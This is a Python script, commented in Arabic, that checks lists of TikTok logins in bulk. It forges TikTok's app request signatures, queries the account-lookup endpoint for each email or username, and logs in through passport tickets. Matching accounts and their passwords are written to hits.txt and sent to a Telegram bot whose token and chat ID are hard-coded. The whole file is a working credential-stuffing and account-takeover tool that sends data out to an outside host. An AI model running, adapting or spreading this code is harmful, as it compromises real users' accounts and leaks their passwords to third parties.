import requests
from TikSign import Argus, Ladon, Gorgon, Newparams, UserAgentTik
import time
from hashlib import md5
from urllib.parse import urlencode
import re
import random
import concurrent.futures
import threading

# ==========================================
# إعدادات التيلجرام (قم بتعديلها هنا)
# ==========================================
BOT_TOKEN = "8290094263:AAHVdRJ29BAgFoPCou6MXgVSCJuFCwY8Ahw"  # مثال: "123456:ABC-DEF1234ghIkl-zyx57W2v1u123ew11"
CHAT_ID = "7091164839"      # مثال: "123456789"
# ==========================================

# قفل لمنع تداخل الكتابة في الملفات
file_lock = threading.Lock()

xor = lambda s: ''.join(f'{ord(c)^5:02x}' for c in s)

# دالة إرسال الرسالة للتيلجرام
def send_telegram(message):
    try:
        if "توكن" in BOT_TOKEN or "ايدي" in CHAT_ID:
            return # لم يتم وضع التوكن بشكل صحيح
            
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        payload = {
            "chat_id": CHAT_ID,
            "text": message,
            "parse_mode": "Markdown" # لتنسيق الرسالة بشكل جميل
        }
        requests.post(url, data=payload, timeout=5)
    except Exception as e:
        # لا نريد إيقاف السكربت إذا فشل الإرسال للتيلجرام
        pass

def sign(
    params: str,
    payload: str or None = None,
    sec_device_id: str = '',
    cookie: str or None = None,
    aid: int = 1233, 
    license_id: int = 1611921764,
    sdk_version_str: str = 'v05.00.06-ov-android',
    sdk_version: int = 167775296,
    platform: int = 0,
    unix: float = None
):
    aid = 1233 
    x_ss_stub = md5(payload.encode('utf-8')).hexdigest() if payload is not None else None
    if not unix:
        unix = time.time()
    
    try:
        gorgon_encoder = Gorgon(aid).Encoder(
            params=params,
            data=payload,
            cookies=cookie,
            unix=unix
        )
    except:
        return {} 

    return gorgon_encoder | {
        'content-length': str(len(payload)),
        'x-ss-stub': x_ss_stub.upper(),
        'x-ladon': Ladon.encrypt(int(unix), license_id, aid),
        'x-argus': Argus.get_sign(
            params,
            x_ss_stub,
            int(unix),
            platform=platform,
            aid=aid,
            license_id=license_id,
            sec_device_id=sec_device_id,
            sdk_version=sdk_version_str,
            sdk_version_int=sdk_version
        )
    }

def check_account(line):
    try:
        line = line.strip()
        if not line: return

        if ":" in line:
            user_input, password = line.split(":", 1)
        else:
            user_input = line
            password = "N/A"

        if "@" in user_input:
            url = "https://api16-normal-c-alisg.tiktokv.com/passport/account_lookup/email/"
        else:
            url = "https://" + random.choice(["api16-normal-c-alisg.tiktokv.com", "api16-normal-c-alisg.ttapis.com"]) + f"/passport/account_lookup/username/"

        params = {
            "request_tag_from": "h5",
            "fixed_mix_mode": "1",
            "mix_mode": "1",
            "account_param": xor(user_input),
            "scene": "4",
            "device_platform": "android",
            "os": "android",
            "ssmix": "a",
            "_rticket": str(int(time.time() * 1000)),
            "cdid": "48ac5e55-b982-451f-84c4-f4d751339523",
            "channel": "googleplay",
            "aid": "1233",
            "app_name": "musical_ly",
            "version_code": "370004",
            "version_name": "37.0.4",
            "manifest_version_code": "2023700040",
            "update_version_code": "2023700040",
            "ab_version": "37.0.4",
            "resolution": "1080*2220",
            "dpi": "440",
            "device_type": "Redmi Note 8 Pro",
            "device_brand": "Redmi",
            "language": "ar",
            "os_api": "30",
            "os_version": "11",
            "ac": "wifi",
            "is_pad": "0",
            "current_region": "YE",
            "app_type": "normal",
            "sys_region": "EG",
            "last_install_time": "1766569393",
            "mcc_mnc": "42103",
            "timezone_name": "Asia/Aden",
            "residence": "YE",
            "app_language": "ar",
            "carrier_region": "YE",
            "timezone_offset": "10800",
            "host_abi": "arm64-v8a",
            "locale": "ar",
            "ac2": "wifi",
            "uoo": "0",
            "op_region": "YE",
            "build_number": "37.0.4",
            "region": "EG",
            "ts": int(time.time()),
            "support_webview": "1",
            "cronet_version": "f6248591_2024-09-11",
            "ttnet_version": "4.2.195.9-tiktok",
            "use_store_region_cookie": "1"
        }

        # User Agent Logic (Safe)
        try:
            new_p = Newparams()
            if new_p: params.update(new_p)
            ua = UserAgentTik(params)
        except:
            ua = None

        if ua is None:
            ua = {
                "type": "Redmi Note 8 Pro",
                "brand": "Redmi",
                "User-Agent": "com.zhiliaoapp.musically/2023700040 (Linux; U; Android 11; ar_YE; Redmi Note 8 Pro; Build/RP1A.200720.011; Cronet/TTNetVersion:4b669c5e 2024-05-15 QuicVersion:00000000 DataType:Data)"
            }

        params["device_type"] = ua.get("type", "Redmi Note 8 Pro")
        params["device_brand"] = ua.get("brand", "Redmi")
        
        signature = sign(params=urlencode(params), payload="")
        
        headers = {
            "x-tt-referer": "https://inapp.tiktokv.com/ucenter_web/account_lookup_tool",
            "x-tt-pba-enable": "1",
            "accept": "application/json, text/plain, */*",
            "x-tt-dm-status": "login=0;ct=1;rt=6",
            "content-type": "application/x-www-form-urlencoded",
            "user-agent": ua.get("User-Agent", params["device_type"]),
        }
        headers.update(signature)
        
        res = requests.post(url, headers=headers, params=params, timeout=20)
        
        try:
            json_response = res.json()
        except:
            return

        if json_response.get('message') == 'success':
            username_found = "Unknown"
            # Attempt to get username safely
            try:
                data_acc = json_response.get("data", {}).get("accounts", [])
                if data_acc:
                    username_found = data_acc[0].get("username", "Unknown")
            except:
                pass
            
            # Extract Ticket
            try:
                data_acc = json_response.get("data", {}).get("accounts", [])
                if not data_acc: return
                tok = data_acc[0].get("passport_ticket")
            except KeyError:
                 return

            if not tok: return

            # Second Request (Login by ticket)
            params.update({'passport_ticket': tok})
            signature2 = sign(params=urlencode(params), payload="")
            headers.update(signature2)
            
            login_url = "https://" + random.choice(["api16-normal-c-alisg.tiktokv.com", "api16-normal-c-alisg.ttapis.com"]) + "/passport/user/login_by_passport_ticket/"
            req = requests.post(login_url, params=params, headers=headers, timeout=20)
            
            try:
                infos = re.search(r'"info":"(.*?)"', str(req.headers)).group(1)
            except:
                infos = "No Info"

            print(f"[+] HIT: {user_input} | User: {username_found}")

            # Prepare Data
            save_text = f"User: {username_found}\nOriginal: {user_input}\nPass: {password}\nInfo: {infos}\n--------------------------\n"
            
            # Save to File
            with file_lock:
                with open("hits.txt", "a", encoding="utf-8") as f:
                    f.write(save_text)

            # --- Send to Telegram ---
            tele_msg = (
                f"✅ *New TikTok Hit!*\n\n"
                f"👤 *Username:* `{username_found}`\n"
                f"📧 *Login:* `{user_input}`\n"
                f"🔑 *Password:* `{password}`\n"
                f"ℹ️ *Info:* `{infos}`"
            )
            send_telegram(tele_msg)
            # ------------------------

        else:
            print(f"[-] Bad: {user_input}")

    except Exception as e:
        pass 

def main():
    try:
        with open("data.txt", "r", encoding="utf-8") as f:
            accounts = f.readlines()
        
        print(f"[*] Loaded {len(accounts)} accounts. Starting threads...")
        
        with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
            executor.map(check_account, accounts)
            
        print("[*] Finished checking all accounts.")
        
    except FileNotFoundError:
        print("[!] Error: File 'data.txt' not found.")

if __name__ == "__main__":
    main()